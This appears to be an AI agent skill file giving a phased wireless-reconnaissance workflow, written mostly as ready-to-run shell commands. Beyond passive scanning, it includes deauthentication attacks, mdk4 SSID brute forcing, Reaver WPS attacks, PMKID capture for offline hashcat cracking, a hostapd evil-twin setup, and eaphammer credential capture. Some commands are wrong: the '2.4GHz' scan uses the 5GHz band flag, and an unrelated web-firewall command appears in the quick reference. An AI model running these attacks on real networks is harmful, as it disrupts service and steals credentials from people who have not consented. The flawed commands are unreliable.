---
name: wireless-network-recon
description: >
  WiFi discovery with airodump-ng, SSID enumeration, hidden network detection, signal analysis,
  client enumeration, probe request capture, WiFi Pineapple.
  Use when performing wireless network reconnaissance or WiFi security assessment.
---

# Wireless Network Reconnaissance

## Purpose

Wireless network reconnaissance identifies WiFi access points, connected clients, hidden networks,
and security configurations in the target environment. This information reveals attack vectors such
as weak encryption, rogue access points, client-side attacks via probe requests, and opportunities
for evil twin deployments. Thorough wireless recon is essential for any engagement that includes
the wireless perimeter.

## Prerequisites

- **Aircrack-ng suite**: `sudo apt install aircrack-ng`
- **Wireless adapter with monitor mode support**: Alfa AWUS036ACH, Alfa AWUS036ACM, or similar
- **Wireshark/tshark**: `sudo apt install wireshark tshark`
- **Kismet**: `sudo apt install kismet`
- **Bettercap**: `sudo apt install bettercap` or download from GitHub
- **Reaver/Bully**: `sudo apt install reaver bully` (for WPS detection)
- **wash**: Included with Reaver
- **WiFi Pineapple** (optional): Hardware for advanced wireless attacks
- **Physical proximity**: Must be within radio range of target networks
- **Written authorization**: Wireless testing requires explicit scope approval

## Core Workflow

### Phase 1: Adapter Preparation and Monitor Mode

Set up the wireless adapter for passive monitoring.

```bash
# Identify wireless interfaces
iwconfig
iw dev

# Check adapter chipset and capabilities
lsusb
iw phy phy0 info | grep -A 20 "Supported interface modes"

# Kill interfering processes
sudo airmon-ng check kill

# Enable monitor mode
sudo airmon-ng start wlan0

# Verify monitor mode is active
iwconfig wlan0mon

# Alternative: manual monitor mode
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up

# Set specific channel
sudo iwconfig wlan0mon channel 6

# Set regulatory domain for max power
sudo iw reg set US
sudo iwconfig wlan0mon txpower 30
```

### Phase 2: Passive Network Discovery

Capture beacon frames and probe responses to enumerate access points without transmitting.

```bash
# Airodump-ng - full spectrum scan
sudo airodump-ng wlan0mon

# Airodump-ng with output files
sudo airodump-ng wlan0mon -w capture --output-format pcap,csv,kismet

# Scan only 2.4GHz band
sudo airodump-ng wlan0mon --band a

# Scan only 5GHz band
sudo airodump-ng wlan0mon --band a

# Scan both bands
sudo airodump-ng wlan0mon --band abg

# Filter by encryption type
sudo airodump-ng wlan0mon --encrypt WEP
sudo airodump-ng wlan0mon --encrypt WPA
sudo airodump-ng wlan0mon --encrypt OPN

# Kismet for comprehensive wireless monitoring
sudo kismet -c wlan0mon

# Kismet with logging
sudo kismet -c wlan0mon --log-types kismet,pcapng

# Tshark passive capture for beacon analysis
sudo tshark -i wlan0mon -f "type mgt subtype beacon" -T fields \
  -e wlan.sa -e wlan.ssid -e wlan_radio.channel -e wlan.fixed.capabilities.privacy

# Capture all management frames
sudo tshark -i wlan0mon -f "type mgt" -w mgmt-frames.pcap
```

### Phase 3: Hidden Network Detection

Identify access points that do not broadcast their SSID.

```bash
# Airodump-ng shows hidden networks as <length: N>
sudo airodump-ng wlan0mon
# Look for entries with blank SSID and note the BSSID

# Focus on hidden network's channel
sudo airodump-ng wlan0mon -c <channel> --bssid <hidden-bssid>

# Deauth connected client to capture probe response (reveals SSID)
sudo aireplay-ng -0 5 -a <hidden-bssid> -c <client-mac> wlan0mon

# Capture probe responses that reveal hidden SSIDs
sudo tshark -i wlan0mon -f "type mgt subtype probe-resp" -T fields \
  -e wlan.sa -e wlan.ssid

# Bettercap for hidden network discovery
sudo bettercap -iface wlan0mon
# In bettercap console:
# wifi.recon on
# wifi.show

# MDK3/MDK4 SSID brute force (active, noisy)
sudo mdk4 wlan0mon p -t <hidden-bssid> -f ssid-wordlist.txt
```

### Phase 4: Client Enumeration and Probe Analysis

Identify connected clients and their probe requests to understand device behavior.

```bash
# Airodump-ng client tracking for specific AP
sudo airodump-ng wlan0mon -c <channel> --bssid <target-bssid>

# Capture probe requests from all clients
sudo tshark -i wlan0mon -f "type mgt subtype probe-req" -T fields \
  -e wlan.sa -e wlan.ssid -e wlan_radio.signal_dbm

# List unique probe requests (networks clients are seeking)
sudo tshark -i wlan0mon -f "type mgt subtype probe-req" -T fields \
  -e wlan.ssid 2>/dev/null | sort -u

# Map clients to their probed networks
sudo tshark -i wlan0mon -f "type mgt subtype probe-req" -T fields \
  -e wlan.sa -e wlan.ssid 2>/dev/null | sort -u

# Identify device manufacturers from MAC OUI
sudo airodump-ng wlan0mon --manufacturer

# Bettercap client enumeration
sudo bettercap -iface wlan0mon -eval "wifi.recon on; sleep 30; wifi.show; quit"

# Track specific client
sudo airodump-ng wlan0mon --bssid <ap-bssid> -c <channel> --essid <ssid>
```

### Phase 5: Signal Analysis and Physical Mapping

Determine AP locations and coverage areas through signal strength analysis.

```bash
# Airodump-ng with GPS (if GPS dongle available)
sudo airodump-ng wlan0mon --gpsd

# Signal strength monitoring for specific AP
sudo airodump-ng wlan0mon -c <channel> --bssid <target-bssid>
# Monitor PWR column while moving

# Wash - detect WPS-enabled networks
sudo wash -i wlan0mon

# Wash with detailed output
sudo wash -i wlan0mon -C

# Tshark signal strength analysis
sudo tshark -i wlan0mon -f "type mgt subtype beacon" -T fields \
  -e wlan.sa -e wlan.ssid -e wlan_radio.signal_dbm -e wlan_radio.channel \
  2>/dev/null | sort -t$'\t' -k3 -n

# Channel utilization analysis
sudo airodump-ng wlan0mon --band abg -w channel-survey --output-format csv
# Parse CSV to identify channel congestion

# Kismet with GPS tracking
sudo kismet -c wlan0mon --override gps_type=gpsd
```

### Phase 6: Security Configuration Assessment

Determine encryption types, authentication mechanisms, and security posture.

```bash
# Identify WPA version and cipher from airodump-ng output
# ENC column: WEP, WPA, WPA2, WPA3, OPN
# CIPHER column: CCMP, TKIP, WEP
# AUTH column: PSK, MGT (Enterprise), SAE (WPA3)

# Detailed WPA information extraction
sudo tshark -i wlan0mon -f "type mgt subtype beacon" -T fields \
  -e wlan.sa -e wlan.ssid -e wlan.rsn.pcs.type -e wlan.rsn.akms.type \
  -e wlan.wfa.ie.wpa.mcs.type

# Check for WPS vulnerabilities
sudo wash -i wlan0mon -C
# Look for: WPS version, locked status, manufacturer

# Reaver WPS pin detection (active)
sudo reaver -i wlan0mon -b <target-bssid> -vv -K 1

# PMKID capture for offline cracking (WPA2)
sudo hcxdumptool -i wlan0mon --enable_status=1 -o capture.pcapng --filtermode=2 --filterlist_ap=<target-bssid>

# Convert capture for hashcat
sudo hcxpcapngtool -o hash.hc22000 capture.pcapng

# Check for 802.11r (Fast Transition) which may be vulnerable
sudo tshark -i wlan0mon -f "type mgt subtype beacon" -T fields \
  -e wlan.sa -e wlan.ssid -e wlan.rsn.capabilities

# Identify EAP types in Enterprise networks
sudo tshark -i wlan0mon -f "type data" -T fields -e eap.type
```

### Phase 7: WiFi Pineapple Operations

Deploy WiFi Pineapple for rogue AP and evil twin scenarios.

```bash
# WiFi Pineapple initial setup
# Connect via USB/Ethernet to 172.16.42.1:1471

# PineAP - broadcast captured probe requests as beacons
# Enable PineAP daemon via web interface

# Command line control
ssh root@172.16.42.1
pineapple karma on
pineapple pineap start

# Configure evil twin via hostapd (manual alternative)
cat > evil-twin.conf << 'HOSTAPD_CONF'
interface=wlan0
driver=nl80211
ssid=TargetNetworkName
hw_mode=g
channel=6
auth_algs=1
HOSTAPD_CONF
sudo hostapd evil-twin.conf

# Monitor connected victims
sudo bettercap -iface wlan0mon -eval "wifi.recon on; wifi.ap"

# Capture credentials with captive portal
# Use eaphammer for enterprise evil twin
sudo python3 eaphammer --bssid <target-bssid> --essid <target-ssid> --channel <ch> --interface wlan0 --auth wpa-eap --creds
```

### Phase 8: Cleanup and Reporting

```bash
# Disable monitor mode
sudo airmon-ng stop wlan0mon

# Restore managed mode
sudo ip link set wlan0 down
sudo iw dev wlan0 set type managed
sudo ip link set wlan0 up

# Restart network manager
sudo systemctl restart NetworkManager

# Parse airodump-ng CSV output for reporting
cat capture-01.csv | head -50

# Generate summary of discovered networks
awk -F',' 'NR>2 && $1 != "" {print $1","$14","$6","$4}' capture-01.csv | column -t -s','
```

## Quick Reference

| Task | Command |
|------|---------|
| Enable monitor mode | `sudo airmon-ng start wlan0` |
| Full spectrum scan | `sudo airodump-ng wlan0mon` |
| Target specific AP | `sudo airodump-ng -c <ch> --bssid <bssid> wlan0mon` |
| Detect hidden SSIDs | `sudo aireplay-ng -0 5 -a <bssid> wlan0mon` |
| WPS detection | `sudo wash -i wlan0mon` |
| Client probe capture | `sudo tshark -i wlan0mon -f "type mgt subtype probe-req"` |
| WAF fingerprint | `wafw00f http://<target>/` |
| Signal mapping | Airodump-ng PWR column + GPS |
| Kismet monitoring | `sudo kismet -c wlan0mon` |
| Disable monitor mode | `sudo airmon-ng stop wlan0mon` |

## Constraints

- **Physical proximity required**: Must be within radio range; typical indoor range is 30-100 meters
- **Legal restrictions**: Wireless monitoring laws vary by jurisdiction; passive monitoring may still require authorization
- **Adapter compatibility**: Not all wireless adapters support monitor mode; use tested chipsets (Atheros, Ralink)
- **5GHz limitations**: Many adapters have poor 5GHz support; verify band coverage before testing
- **Deauth attacks are active**: Sending deauthentication frames is detectable and may disrupt services
- **WPA3/SAE resistance**: WPA3 networks resist offline dictionary attacks and PMKID capture
- **Enterprise networks**: 802.1X/EAP networks require different attack approaches than PSK
- **Channel hopping**: Scanning across channels means you miss frames on other channels; focus when needed
- **Environmental interference**: Physical obstacles, other radio sources, and weather affect results
- **Evidence handling**: Captured wireless traffic may contain sensitive data; handle according to engagement rules
